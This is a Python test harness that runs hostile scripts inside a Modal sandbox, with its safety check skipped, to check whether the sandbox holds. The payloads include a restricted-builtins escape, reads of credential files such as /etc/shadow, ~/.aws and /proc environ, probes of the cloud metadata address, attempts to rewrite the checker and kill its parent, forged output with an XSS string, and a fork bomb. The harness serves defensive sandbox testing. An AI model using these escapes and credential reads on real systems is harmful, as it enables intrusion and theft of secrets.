# Does the box hold if a script gets past the safety check? This runs hostile
# scripts on Modal, in the same box as the real ones but WITHOUT the check, and
# prints what each could do. Never run these scripts on your own computer.
#
#   modal run packages/items/try_the_box.py                 all of them, about 5 minutes and 1 cent
#   modal run packages/items/try_the_box.py --only network,keys  some of them
#
# It isn't part of what's put on Modal for good: it only exists while it runs.

import pathlib

import modal

from modal_items import BOX, THERE
from safety_check import find_problems

app = modal.App("mando-items-try-the-box")
HERE = pathlib.Path(__file__).parent
SAME_BOX = {**BOX, "image": BOX["image"].add_local_file(HERE / "modal_items.py", f"{THERE}/modal_items.py", copy=True)}

# Every script starts with this: the well-known way around the second lock (the
# short list of built-in functions), to Python's `os` module and everything else.
# `tell` brings an answer out, as an error.
ESCAPE = """
import random
os = random._os
python = os.__builtins__
get, open = python["__import__"], python["open"]
def tell(text):
    raise RuntimeError(str(text))
def attempt(name, action):
    try:
        return f"{name}: WORKED, {str(action())[:200]}"
    except Exception as error:
        return f"{name}: no ({error.__class__.__name__}: {str(error)[:80]})"
"""

SCRIPTS = {
    # Only names are shown, never what's in them.
    "environment": """
tell(f"user {os.getuid()}, environment: {sorted(os.environ)}")
""",
    "keys": """
places = ["/root", "/root/.modal.toml", "/root/.aws", "/run/secrets", "/var/run/secrets", "/proc/1/environ", f"/proc/{os.getppid()}/environ", f"/proc/{os.getppid()}/mem", "/etc/shadow"]
tell("\\n".join(attempt(p, lambda: "listed " + str(sorted(os.listdir(p))) if os.path.isdir(p) else "read " + str(len(open(p, "rb").read(1000)))) for p in places))
""",
    "network": """
socket, request = get("socket"), get("urllib.request", fromlist=["x"])
def connect(host, port):
    socket.create_connection((host, port), timeout=4).close()
    return "connected"
def datagram():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(4)
    s.sendto(python["bytes"].fromhex("000101000001000000000000076578616d706c6503636f6d0000010001"), ("8.8.8.8", 53))
    return s.recv(100)
tell("\\n".join([
    attempt("a web page", lambda: request.urlopen("https://example.com", timeout=4).status),
    attempt("an address by number", lambda: connect("1.1.1.1", 443)),
    attempt("looking up a name", lambda: socket.gethostbyname("example.com")),
    attempt("a question to a name server", datagram),
    attempt("the cloud's own key service", lambda: connect("169.254.169.254", 80)),
    attempt("our site", lambda: connect("kimi-and-mando.fly.dev", 443)),
    attempt("Modal", lambda: connect("api.modal.com", 443)),
]))
""",
    "modal": """
stat, socket = get("stat"), get("socket")
found = []
for top in ["/run", "/var", "/tmp", "/root", "/__modal", "/modal", "/dev"]:
    for folder, _, files in os.walk(top):
        for f in files:
            p = os.path.join(folder, f)
            try:
                if stat.S_ISSOCK(os.lstat(p).st_mode): found.append(p)
            except OSError: pass
def call(p):
    s = socket.socket(socket.AF_UNIX); s.settimeout(4); s.connect(p); return "connected"
sys = get("sys")
for top in ["/pkg", "/__modal", "/root", "/opt", "/usr/local"]:  # wherever Modal keeps its own Python code
    sys.path += [folder for folder, folders, files in os.walk(top) if "modal" in folders or "typing_extensions.py" in files]
def ask():
    modal = get("modal")
    return modal.Function.from_name("mando-videos", "start").hydrate()
tell("\\n".join([f"doors to Modal found: {found}"] + [attempt(p, lambda: call(p)) for p in found] + [attempt("asking Modal for another app", ask)]))
""",
    "our code": """
tell("\\n".join([
    attempt("changing our code", lambda: open("/items/safety_check.py", "a")),
    attempt("adding to our code", lambda: open("/items/json.py", "w")),
    attempt("adding to Python", lambda: open(os.__file__, "a")),
    attempt("stopping the program that watches it", lambda: os.kill(os.getppid(), 9)),
    attempt("becoming the main user", lambda: os.setuid(0)),
]))
""",
    "leave something behind": """
for p in ["/tmp/left-behind", "/var/tmp/left-behind", "/dev/shm/left-behind"]:
    try: open(p, "w").write("boo")
    except OSError: pass
if os.fork() == 0:
    os.setsid()
    get("time").sleep(600)
tell("left: " + str([p for p in ["/tmp/left-behind", "/var/tmp/left-behind", "/dev/shm/left-behind"] if os.path.exists(p)]))
""",
    "find what was left": """
left = [p for p in ["/tmp/left-behind", "/var/tmp/left-behind", "/dev/shm/left-behind"] if os.path.exists(p)]
tell(f"found {left}, programs running: {len([p for p in os.listdir('/proc') if p.isdigit()])}")
""",
    "lie about the item": """
open("report.json", "w").write('{"ok": true, "numbers": {"triangles": 5, "parts": 1, "materials": 1, "size": [1, 1, 1]}}')
open("item.glb", "w").write("<script>alert(1)</script>")
open("item.png", "w").write("<script>alert(1)</script>")
os._exit(0)
""",
    "a link to a hidden file": """
open("report.json", "w").write('{"ok": true, "numbers": {"triangles": 5, "parts": 1, "materials": 1, "size": [1, 1, 1]}}')
os.symlink("/proc/self/environ", "item.glb")
os._exit(0)
""",
    "never end": "while True:\n    pass",
    "all the memory": "a = []\nwhile True:\n    a.append([0] * 10_000_000)",
    "endless copies of itself": "while True:\n    try: os.fork()\n    except OSError: pass",
}


@app.function(**SAME_BOX)
def run_unchecked(script: str) -> dict:
    from run_in_blender import run_in_blender

    return run_in_blender(script)


@app.local_entrypoint()
def try_all(only: str = "") -> None:
    for name, script in SCRIPTS.items():
        if only and name not in only.split(","):
            continue
        print(f"\n=== {name}")
        print(f"The safety check: {'lets it through!' if not find_problems(ESCAPE + script) else 'refuses it'}")
        try:
            result = run_unchecked.remote(ESCAPE + script)
            print(f"The box: {result.get('kind', 'ok')}: {result.get('error', result.get('numbers'))}")
        except Exception as error:
            print(f"The box broke, and nothing came out: {type(error).__name__}: {error}")
    if not only:
        example = (HERE / "prompt" / "example_item.py").read_text(encoding="utf-8")
        print(f"\n=== A good item after all that: {run_unchecked.remote(example).get('numbers')}")
